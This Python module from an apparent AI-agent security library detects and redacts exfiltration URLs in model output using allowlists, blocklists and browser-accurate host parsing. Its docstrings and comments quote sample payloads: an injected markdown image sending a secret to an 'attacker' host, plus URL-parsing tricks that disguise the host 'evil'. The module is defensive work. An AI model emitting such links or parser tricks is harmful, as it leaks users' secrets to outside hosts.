"""Exfiltration links: image/link host allowlists, egress profiles, blocklists."""

from __future__ import annotations

import dataclasses
import re
import unicodedata
from collections.abc import Callable, Sequence
from typing import Any
from urllib.parse import unquote, urlsplit

from agentsec import rules
from agentsec.middleware.validators.base import Action, Violation, redact_hmac, redact_key
from agentsec.middleware.validators.decoding import _unescape
from agentsec.middleware.validators.leaks import SecretLeakValidator
from agentsec.middleware.validators.markdown import _outside_fences
from agentsec.middleware.validators.markdown import markdown_renderer as _check_renderer
from agentsec.middleware.validators.readings import _variants
from agentsec.middleware.validators.urls import (
    _DATA_URL_DEPTH,
    _NO_HOST,
    _URL_TRIM,
    _data_url_texts,
    _diagram_urls,
    _fetched_urls,
    _linked_urls,
)

_RULES = rules.load("detection", "validators")


# A query or fragment value that is encoded data: base64 (upper, lower and digits) or hex.
# One click sends it, like a credential: ?d=c2VjcmV0LWNvZGU. Ids in links are short
# (?v=dQw4w9WgXcQ) or in the path; so is a single-page app's route in the fragment (#/Users/x,
# #!/x), whose segments are checked no more than a path's.
_LINK_DATA = _RULES.compile("link_data")


def _host_allowed(host: str, allowed: Sequence[str]) -> bool:
    from agentsec.sandbox.validators import host_matches as _host_matches

    # An IPv6 zone ID ("[::1%25.good.com]") is free text that curl drops before connecting to
    # the bare address; _host_matches never matches an IP literal against "*.". Only an IPv6
    # host has ":", so a percent-encoded DNS name under an allowed suffix still matches.
    return not (":" in host and "%" in host) and _host_matches(host, allowed)


def _host_detail(key: bytes | None, host: str | None) -> dict[str, Any] | None:
    """A flagged URL's host as a keyed fingerprint (the host itself is withheld output), or
    nothing without ``dlp.fingerprint_key``: a plain hash of a domain is reversed from a list."""
    if not host:
        return {"host": None}
    return None if key is None else {"host_hmac": redact_hmac(key, host)}


# Controls that end a URL in the patterns here but not in every client: CommonMark reads U+0000 as
# U+FFFD, and GFM's bare URL and Python-Markdown's definition end only at whitespace.
_CONTROL = re.compile(r"[\x00-\x08\x0e-\x1f\x7f]")
_WORD = re.compile(r"[^\t-\r ]+")


def _controls_read(text: str) -> str:
    """``text`` with each control character that can be in a URL's userinfo as U+FFFD, so
    "https://ok.com\\x00@evil" is read whole. Only one with an "@", or what can decode to one,
    after it in its word: "https://ok.com\\x1b[0m" (terminal colour) stays the host ok.com."""
    if not _CONTROL.search(text):
        return text

    def read(m: re.Match[str]) -> str:
        at = max(map(m[0].rfind, "@&\\%")) + 1
        return _CONTROL.sub("\ufffd", m[0][:at]) + m[0][at:]

    return _WORD.sub(read, text)


class ExfilLinkValidator:
    """Flags URLs that could smuggle data out when a client renders or fetches them.

    Markdown/HTML images are auto-fetched by many chat UIs, so an injected
    ``![x](https://attacker/?d=<secret>)`` leaks with zero user interaction.
    Any URL to a host outside ``allowed_hosts`` is reported. Images are always
    treated as violations; plain links honour ``links_action``, except that a link carrying
    a credential gets ``action``: one click sends it. Markup in a fenced code block is shown
    as code, so its URLs are links, not images; but a ``mermaid`` block is drawn, and every URL
    in it counts as an image.
    """

    name = "exfil_link"

    def __init__(
        self,
        allowed_hosts: Sequence[str] = (),
        *,
        action: Action = Action.REDACT,
        links_action: Action | None = None,
        fingerprint_key: bytes | None = None,
        markdown_renderer: str = "python-markdown",
    ) -> None:
        self.allowed_hosts = tuple(allowed_hosts)
        self.action = action
        self.links_action = links_action or action
        self._redact_key = redact_key(fingerprint_key)  # host_hmac in details; none without
        self.markdown_renderer = _check_renderer(markdown_renderer)

    def _found_urls(self, text: str) -> tuple[list[str], list[str]]:
        """_external_urls of ``text`` cut at control characters and read past them (see
        _controls_read): a client may do either."""
        images, links = self._external_urls(text)
        if (whole := _controls_read(text)) != text:
            more = self._external_urls(whole)
            images = list(dict.fromkeys(images + more[0]))
            links = list(dict.fromkeys(links + more[1]))
        return images, links

    def _external_urls(self, text: str) -> tuple[list[str], list[str]]:
        images = _fetched_urls(
            _outside_fences(text, self.markdown_renderer), self.markdown_renderer
        ) + [u for u in _diagram_urls(text) if not self._host_less(u)]
        image_set = set(images)
        bad_images = [u for u in images if self._bad_hosts(u)]
        # A link with no host ("//", "https:") cannot reach another host, and sanitize cannot
        # remove it, so counting it would withhold answers such as code with "fn[x](// ...".
        bad_links = [
            u
            for u in _linked_urls(text, self.markdown_renderer)
            if u not in image_set and not self._host_less(u) and self._bad_hosts(u)
        ]
        return bad_images, bad_links

    @classmethod
    def _host_less(cls, url: str) -> bool:
        """True for a scheme or slashes with no host ("https:", "//"). Host characters are legal
        scheme characters, so "www.evil.example:" also looks like a bare scheme, but GFM drops
        the trailing ":" and links to http://www.evil.example: only skip what has no host."""
        return bool(_NO_HOST.fullmatch(url)) and cls._fetch_host(url)[1] is None

    @staticmethod
    def _fetch_hosts(url: str, depth: int = 0) -> list[tuple[bool, str | None]]:
        """_fetch_host of ``url`` as written and with character references decoded.

        Attribute values and markdown destinations are decoded once; a <style> element's
        text, autolinks and bare URLs are not, so "https://ok.com&num;@evil" goes to evil
        there. Both readings are checked, which fails closed.

        A data: URL is decoded and the URLs it fetches are read instead: as a stylesheet
        ("data:text/css,@import url(https%3A//evil)") it imports them with no click. One that
        cannot be decoded, or nested past _DATA_URL_DEPTH, reads as an unreadable host.

        A host ending in "&" is dropped: it is what the raw reading of "https://ok.com&#47;x"
        gives when "#" cuts it. No public TLD and no IP literal ends in "&", so it reaches no
        server, and the decoded reading of the same URL is still checked. A host with "&"
        anywhere else ("ok.com&sol;.evil.example") can be a subdomain and is kept."""
        readings: dict[tuple[bool, str | None], None] = {}
        for u in dict.fromkeys((url, _unescape(url))):
            try:
                texts = _data_url_texts(u)
            except ValueError:  # base64 a browser cannot decode: fail closed
                texts = []
            if texts is None:
                readings[ExfilLinkValidator._fetch_host(u)] = None
                # A markdown renderer percent-encodes a "\" it keeps ("ok.com\a@evil" is
                # "ok.com%5Ca@evil", host evil). A host still holding "%5C" fails to parse in
                # a browser and reaches no server, so only a reading past it counts.
                if "\\" in u:
                    pct = ExfilLinkValidator._fetch_host(u.replace("\\", "%5C"))
                    if "%5c" not in (pct[1] or "").lower():
                        readings[pct] = None
            elif not texts or depth >= _DATA_URL_DEPTH:
                readings[(True, None)] = None  # unreadable: an http(s) URL with no host
            else:
                # A data: stylesheet's @import and url() are fetched with no click.
                for inner in dict.fromkeys(i for t in texts for i in _fetched_urls(t)):
                    readings.update(
                        dict.fromkeys(ExfilLinkValidator._fetch_hosts(inner, depth + 1))
                    )
        return [r for r in readings if not (r[1] or "").endswith("&")]

    def _bad_hosts(self, url: str) -> list[str | None]:
        """Hosts of the readings of ``url`` that fail the check; None is an unreadable host."""
        return [
            host
            for is_http, host in self._fetch_hosts(url)
            # An http(s) URL whose host we cannot read is treated as external (fail closed).
            if is_http and (host is None or not _host_allowed(host, self.allowed_hosts))
        ]

    @staticmethod
    def _fetch_host(url: str) -> tuple[bool, str | None]:
        """``(is_http, host)`` as a browser would fetch ``url``; host None if unreadable.

        urlsplit disagrees with browsers (the WHATWG URL parser) in ways that hide the
        real host, so normalise first:
        - tabs/newlines are dropped and "\\" is read as "/", so "https://evil\\@ok/"
          goes to evil, not ok (_fetch_hosts also reads "\\" as a markdown renderer
          writes it, "%5C");
        - "//host/x" is a network-path reference fetched from ``host`` with the page's
          scheme;
        - for http(s), any number of slashes after the scheme is accepted, so
          "https:/evil/" and "https:///evil/" both go to evil;
        - leading/trailing spaces (Unicode ones too) and controls are stripped, so
          " https://evil" goes to evil (_fetch_hosts also reads it with character
          references decoded, so "https&#58;//evil" goes to evil);
        - "www.host/x" is read as "http://www.host/x", as GFM autolinks it.
        """
        url = url.strip(_URL_TRIM)
        url = re.sub(r"[\t\n\r]", "", url).replace("\\", "/")
        if url.startswith("//"):
            url = "https:" + url
        elif url[:4].lower() == "www.":
            url = "http://" + url
        m = re.match(r"(?i)(https?):/*", url)
        if not m:
            # relative URLs fetch nothing new; _fetch_hosts reads data: URLs, and
            # DangerousContentValidator javascript: ones
            return False, None
        try:
            return True, urlsplit(f"{m.group(1)}://{url[m.end() :]}").hostname
        except ValueError:  # e.g. a malformed "[...]" host
            return True, None

    def refuses_target(self, url: str) -> bool:
        """Whether ``url``, a bare URL reference (a response header's target, no markup around
        it), names a host outside ``allowed_hosts``: "//host" and any scheme with a host too."""
        url = re.sub(r"[\t\n\r]", "", url.strip(_URL_TRIM))
        # A browser takes any number of slashes after ws:, wss: and ftp:, as after https:.
        url = re.sub(r"(?i)^(?:(?:wss?|ftp):|[a-z][a-z0-9+.-]*:[\\/]{2})", "https://", url)
        return not self._host_less(url) and bool(self._bad_hosts(url))

    def _link_action(self, url: str) -> Action:
        # The decoded reading too: pa%73sword=hunter2 is password=hunter2 to the server.
        if self.links_action == Action.WARN and (
            SecretLeakValidator().check(url)
            or SecretLeakValidator().check(unquote(url))
            or _LINK_DATA.search(unquote(url))
        ):
            return self.action
        return self.links_action

    def check(self, text: str) -> list[Violation]:
        images, links = self._found_urls(text)

        # Messages reach the audit log: the host is withheld output (a canary or key can sit in
        # it), so the record carries only its fingerprint.
        def found(what: str, u: str, action: Action) -> Violation:
            host = self._bad_hosts(u)[0]
            return Violation(self.name, what, action, detail=_host_detail(self._redact_key, host))

        out = [found("external image URL", u, self.action) for u in images]
        out += [found("external URL", u, self._link_action(u)) for u in links]
        return out

    def sanitize(self, text: str) -> str:
        # As check reads them: a URL refused only where a control character cuts it goes too.
        images, links = (
            {written for u in urls for written in (u, _CONTROL.sub("\ufffd", u))}
            for urls in self._found_urls(text)
        )
        text = _controls_read(text)  # what is left, every client reads the same way
        for u in sorted(images, key=len, reverse=True):
            # A scheme or "//" with no host ("https:", "//") has nothing to remove, and
            # replacing it would rewrite every link in the answer. Left alone it is still a
            # violation: OutputGuard's re-check then blocks the answer.
            if not self._host_less(u):
                text = text.replace(u, "[removed-external-url]")
        for u in sorted(links, key=len, reverse=True):
            if self._link_action(u) == Action.REDACT:
                text = text.replace(u, "[removed-external-url]")
        return text


# Any http(s) URL or "www." name anywhere in the text, markup or not ("https:evil" and
# "https:/evil" are fetched from evil too). Ends only at an ASCII space, a control or a quote.
_ANY_URL = _RULES.compile("any_url")
# What GFM drops from the end of an autolink: never part of the URL a click follows.
_PROSE_TAIL = ".,;:!?)"
_EMPHASIS_TAIL = "*_~"
# A URL whose authority ends before its end ("https://h/", "www.h?x"): trimming its tail
# cannot touch the host.
_SCHEME_SLASHES = _RULES.compile("scheme_slashes")


def _has_path(url: str) -> bool:
    rest = url[_SCHEME_SLASHES.match(url).end() :]  # type: ignore[union-attr]  # always matches
    return any(c in rest for c in "/\\?#")


# Where a URL can start in the text after a "]" (linkify reads "//host" too).
_NEXT_URL = re.compile(r"(?i)https?:[/\\]*|//|(?=www\.)")


def _shown_urls(url: str) -> list[str]:
    """``url``, read where code marks are gone (`https://ok.com`), without the text after them,
    and the URLs in that text ("[https://ok.com](https://ok.com/a)"). No host ends in this
    punctuation or holds a "]", which is only userinfo before an "@"."""
    urls = [url]
    if not any(c in part.partition("]")[2] for part in url.split("/") for c in "@&"):
        head, *rest = url.split("]")
        rest += [after for text in rest for after in text.split(")")[1:]]  # past a link's end
        starts = ((text, _NEXT_URL.search(text)) for text in rest)
        urls = [head, *("https://" + text[m.end() :] for text, m in starts if m)]
    return [u.rstrip(_PROSE_TAIL + _EMPHASIS_TAIL + "|") for u in urls]


class _FromProfile:
    """Default marker: take the setting from the profile."""


FROM_PROFILE = _FromProfile()


class EgressAllowlistValidator(ExfilLinkValidator):
    """Every URL in the output must point at an allowed domain: images, links and bare text.

    :class:`ExfilLinkValidator` decides by markup what a client fetches (an image, a srcset,
    a stylesheet) and what needs a click, and lets plain links through with ``links_action``.
    That takes a parser for every way markdown and HTML can hide a fetch. With an allowlist
    of the domains answers may point at, none of that matters: any http(s) or "www." URL to
    another host, in any markup, in a code block, or only after decoding (entities, escapes,
    percent-encoding), is removed; if it cannot be removed the answer is withheld. ``allowed``
    takes exact hosts and ``*.example.com`` for subdomains. An empty list allows no URL.

    Costs utility where answers cite the web: list the domains they may cite.
    """

    name = "egress_allowlist"

    def __init__(
        self,
        allowed: Sequence[str],
        *,
        action: Action = Action.REDACT,
        fingerprint_key: bytes | None = None,
        markdown_renderer: str = "python-markdown",
    ) -> None:
        # WARN reports every URL off the list and changes nothing: profile monitor.
        super().__init__(
            allowed,
            action=action,
            links_action=action,
            fingerprint_key=fingerprint_key,
            markdown_renderer=markdown_renderer,
        )

    def _bad_hosts(self, url: str) -> list[str | None]:
        bad = super()._bad_hosts(url)
        # "(see https://ok.com/docs)." in prose: the ")." is not part of the link. Trimmed
        # only after a path, where it cannot reach the host: "https://ok.com)" in an href goes
        # to the host "ok.com)", so a host-final tail is never trimmed (fails closed: a bare
        # "(https://ok.com)" in prose is removed too), but for a closing code mark, in no host.
        trimmed = url.rstrip(_PROSE_TAIL + _EMPHASIS_TAIL)
        if not _has_path(trimmed):
            trimmed = trimmed.rstrip("`") if trimmed.endswith("`") else url
        if bad and trimmed != url and not super()._bad_hosts(trimmed):
            return []
        return bad

    def _external_urls(self, text: str) -> tuple[list[str], list[str]]:
        images, links = super()._external_urls(text)
        seen = set(images) | set(links)
        for reading in (text, *_variants(text)):
            if "http" in reading.lower() or "www." in reading.lower():
                links += [
                    u
                    for u in dict.fromkeys(_ANY_URL.findall(reading))
                    if u not in seen
                    and self._bad_hosts(u)
                    # Raw, sanitize can cut it; found only decoded, it withholds the answer.
                    and (reading is text or any(map(self._bad_hosts, _shown_urls(u))))
                ]
                seen.update(links)
        return images, links

    def sanitize(self, text: str) -> str:
        text = super().sanitize(text)
        # Read rendered, "`https://ok.com`<br>EU" joins the host to the next word. Cutting the hosts
        # that code marks end leaves the rest of the answer; what else is found still withholds it.
        if self.links_action == Action.REDACT and self.check(text):
            text = _ANY_URL.sub(
                lambda m: (
                    "[removed-external-url]"
                    if text.startswith("`", m.end()) and not _has_path(m[0])
                    else m[0]
                ),
                text,
            )
        return text

    def check(self, text: str) -> list[Violation]:
        return [
            dataclasses.replace(
                v, detail={**(v.detail or {}), "reason_code": "egress.not_allowlisted"}
            )
            for v in super().check(text)
        ]


# Code points UTS-46 maps to nothing: soft hyphen, zero-width space, word joiner, BOM, the
# combining grapheme joiner and variation selectors. "a\u00adb.example" is a.b... to a browser.
_UTS46_IGNORED = frozenset(
    [0xAD, 0x34F, *range(0x180B, 0x180E), 0x180F, 0x200B, 0x2060, 0x2064, *range(0xFE00, 0xFE10)]
    + [0xFEFF, *range(0x1BCA0, 0x1BCA4), *range(0xE0100, 0xE01F0)]
)  # code point sets, not a regex class: CodeQL misreads non-BMP ranges in a class
# Every Default_Ignorable_Code_Point. Those not dropped above (the Hangul fillers, U+17B4/5) are
# ignored only by newer UTS-46 tables, so such a host is refused rather than guessed at.
_DEFAULT_IGNORABLE = frozenset(
    [0xAD, 0x34F, 0x61C, 0x115F, 0x1160, 0x17B4, 0x17B5, *range(0x180B, 0x1810)]
    + [*range(0x200B, 0x2010), *range(0x202A, 0x202F), *range(0x2060, 0x2070), 0x3164]
    + [*range(0xFE00, 0xFE10), 0xFEFF, 0xFFA0, *range(0xFFF0, 0xFFF9), *range(0x1BCA0, 0x1BCA4)]
    + [*range(0x1D173, 0x1D17B), *range(0xE0000, 0xE1000)]
)

_UTS46_DEVIATIONS = {"\u00df": "\u00df", "\u03c2": "\u03c2", "\u1e9e": "\u00df"}


def _browser_host(raw: str) -> str | None:
    """A urlsplit hostname as a WHATWG browser connects to it, or None if it cannot be read.

    Browsers percent-decode the host and apply UTS-46 (non-transitional) mapping, so
    "a%2Db.example", "\uff41-b.example" and "a-b\u3002example" all reach a-b.example. The
    mapping here is NFKC plus case folding with ignored code points dropped, keeping "\u00df"
    and "\u03c2" as browsers do. Other format characters (joiners, bidi controls), other
    default-ignorable code points and code points Python's Unicode tables do not know are
    refused: a newer browser may map them to ASCII ("\U0001ccd6" is "a" in Unicode 16).
    """
    from agentsec.sandbox.validators import ascii_host as _ascii_host

    try:
        host = "".join(c for c in unquote(raw, errors="strict") if ord(c) not in _UTS46_IGNORED)
    except UnicodeDecodeError:
        return None
    if not host.isascii():
        if any(ord(c) in _DEFAULT_IGNORABLE for c in host) or any(
            ch.isspace() or unicodedata.category(ch) in {"Cc", "Cf", "Cn", "Co", "Cs"}
            for ch in host
        ):
            return None
        # UTS-46 case-folds (Cherokee, sigma) but keeps the deviations sharp s and final sigma when
        # typed as such; capital sharp s maps to sharp s. Per-character NFKC, then the whole host.
        host = "".join(
            _UTS46_DEVIATIONS.get(ch) or unicodedata.normalize("NFKC", ch).casefold() for ch in host
        )
        host = unicodedata.normalize("NFKC", host).replace("\u3002", ".")
        # Punycode is quadratic in a label's distinct code points, and its output is never shorter
        # than its input, so a host past the 253-character DNS limit is refused before encoding.
        if len(host) > 254:
            return None
        try:
            host = ".".join(
                label if label.isascii() else "xn--" + label.encode("punycode").decode()
                for label in host.split(".")
            )
        except UnicodeError:
            return None
    return _ascii_host(host)


browser_host = _browser_host


class BlocklistLinkValidator(ExfilLinkValidator):
    """Redacts links and images whose host is on an egress blocklist (docs/design/EGRESS_BLOCKLIST.md).

    Reuses ExfilLinkValidator's browser-accurate host parsing, so both agree on the host. Hosts
    are matched against domain lists and IP literals only, never resolved: resolving every link
    in an answer would let a model make the gateway send DNS queries to a domain it chose.
    ``on_hit`` gets audit fields once per host.
    """

    name = "egress_blocklist"

    def __init__(
        self,
        blocklist: Any,
        on_hit: Callable[[dict[str, Any]], object] | None = None,
        *,
        fingerprint_key: bytes | None = None,
    ) -> None:
        super().__init__(action=Action.REDACT, fingerprint_key=fingerprint_key)
        self.blocklist = blocklist
        self._on_hit = on_hit
        self._reported: set[str] = set()  # holdback rescans the same text; audit each host once

    def _bad_hosts(self, url: str) -> list[str | None]:
        # An unreadable host is None, so check() reports it as such, not as blocklisted.
        return [
            raw if hits else None
            for is_http, raw in self._fetch_hosts(url)
            if is_http and (hits := self._hits(url, raw)) != []
        ]

    def _hits(self, url: str, raw: str | None) -> list[Any] | None:
        """Blocklist hits for a host of the URL, or None for a host that is unreadable."""
        from agentsec.sandbox.validators import parse_ip_literal as _parse_ip_literal

        # Fail closed: ExfilLinkValidator passes such a host under a wildcard or links_action=warn.
        host = _browser_host(raw) if raw else None
        if host is None:
            return None
        if self.blocklist.excepted(host):
            return []
        hits = self.blocklist.match_domain(host)
        literal = _parse_ip_literal(host)
        if not hits and literal is not None:
            hits = self.blocklist.match_ip(literal)
        for hit in hits:
            if host not in self._reported and self._on_hit is not None:
                self._reported.add(host)
                # The URL is withheld output: keyed (a plain hash of a short URL is reversed
                # from a list), and absent without dlp.fingerprint_key.
                url_fp = (
                    {}
                    if self._redact_key is None
                    else {"url_hmac": redact_hmac(self._redact_key, url)}
                )
                self._on_hit(
                    {"source": "model_text", "tool": None, "argument": None,
                     **url_fp, **self.blocklist.record(hit, host, None)}
                )  # fmt: skip
        return hits

    def check(self, text: str) -> list[Violation]:
        images, links = self._found_urls(text)

        def found(host: str | None) -> Violation:
            what = "blocklisted URL" if host else "URL with unreadable host"
            return Violation(
                self.name, what, self.action, detail=_host_detail(self._redact_key, host)
            )

        return [found(self._bad_hosts(u)[0]) for u in images + links]
